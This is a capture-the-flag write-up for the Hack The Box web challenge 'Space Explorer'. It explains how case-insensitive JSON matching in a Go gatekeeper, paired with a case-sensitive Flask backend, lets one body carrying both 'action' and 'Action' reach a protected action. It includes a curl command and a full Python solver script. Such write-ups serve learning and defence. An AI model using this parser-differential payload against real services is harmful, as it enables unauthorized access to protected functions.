---
type: challenge
platform: Hack The Box
category: "web"
difficulty: "easy"
status: Documents
date_started: 2026-07-18
date_completed: 2026-07-18
tags:
  - htb
  - challenge
---

# Space Explorer

## Overview

> [!note] Challenge Scenario
>
> > A lost space mission control system suffers from flawed authentication logic between its Sender and Receiver services.
>
> The public Go service exposes `POST /execute` and acts as a gatekeeper for an internal Flask service. The goal is to make Flask execute the protected `getSecureCode` action even though Go explicitly denies that action.

## Enumeration

> [!warning] Not recorded
> No enumeration / reconnaissance steps were recorded in the available material.

## Vulnerability

### Source Analysis

### Public Go sender

The Go service reads the complete request body and unmarshals it into a struct containing one field:

```go
type RequestData struct {
    Action string `json:"action"`
}

body, _ := io.ReadAll(r.Body)
var requestData RequestData
json.Unmarshal(body, &requestData)
```

It forwards the **original raw body** only when the parsed action is `getcosmic`. A direct request for `getSecureCode` is rejected:

```go
switch requestData.Action {
case "getcosmic":
    http.Post("http://localhost:8081/execute", "application/json", bytes.NewBuffer(body))
case "getSecureCode":
    w.Write([]byte("Access denied: Invalid security clearance"))
}
```

### Internal Flask receiver

Flask parses that same raw body into a Python dictionary and reads the exact lowercase key `action`:

```python
data = request.get_json()

if data['action'] == "getcosmic":
    return jsonify(random.choice(COSMIC_ANOMALIES))
elif data['action'] == "getSecureCode":
    return jsonify({"flag": os.getenv("FLAG", "HTB{flag_not_set}")})
```

### Vulnerability

The two JSON parsers disagree about object-name casing:

- Go's `encoding/json` matches JSON names to struct fields case-insensitively. It also processes object members in order, so a later matching member overwrites the earlier value in `RequestData.Action`.
- Python dictionaries use case-sensitive string keys. Therefore, `action` and `Action` remain two distinct entries.

This permits one body to have two meanings:

```json
{ "action": "getSecureCode", "Action": "getcosmic" }
```

Go processes the members as follows:

1. Lowercase `action` sets `RequestData.Action` to `getSecureCode`.
2. Mixed-case `Action` also matches the tagged struct field and overwrites it with `getcosmic`.
3. The final Go-side value is allowed, so the original body is forwarded.

Flask preserves both keys. Its exact lookup of `data['action']` retrieves `getSecureCode`, reaches the protected branch, and returns the flag.

This is not ordinary duplicate-key abuse: using the exact same key twice does not help because both parsers retain the last duplicate value. The exploit requires differently cased keys and the cross-language parser discrepancy.

## Exploitation

The exploit can be sent directly with `curl`:

```bash
curl -s \
  -H 'Content-Type: application/json' \
  --data-binary '{"action":"getSecureCode","Action":"getcosmic"}' \
  'http://TARGET:PORT/execute'
```

The complete solver validates that the response contains an HTB flag:

```python
#!/usr/bin/env python3
import json
import sys
import urllib.request

if len(sys.argv) != 2:
    raise SystemExit(f"Usage: {sys.argv[0]} http://target:port")

url = sys.argv[1].rstrip("/") + "/execute"
payload = b'{"action":"getSecureCode","Action":"getcosmic"}'
request = urllib.request.Request(
    url,
    data=payload,
    headers={"Content-Type": "application/json"},
    method="POST",
)

with urllib.request.urlopen(request, timeout=10) as response:
    result = json.load(response)

flag = result.get("flag")
if not flag or not flag.startswith("HTB{") or not flag.endswith("}"):
    raise SystemExit(f"Unexpected response: {result}")
print(flag)
```

Running the script against the live instance returned the verified flag. Direct access to the internal service was unnecessary. Although `go.mod` lists a JWT package, no JWT code participates in this request path, so that dependency is irrelevant.

## Flag

`HTB{...}`
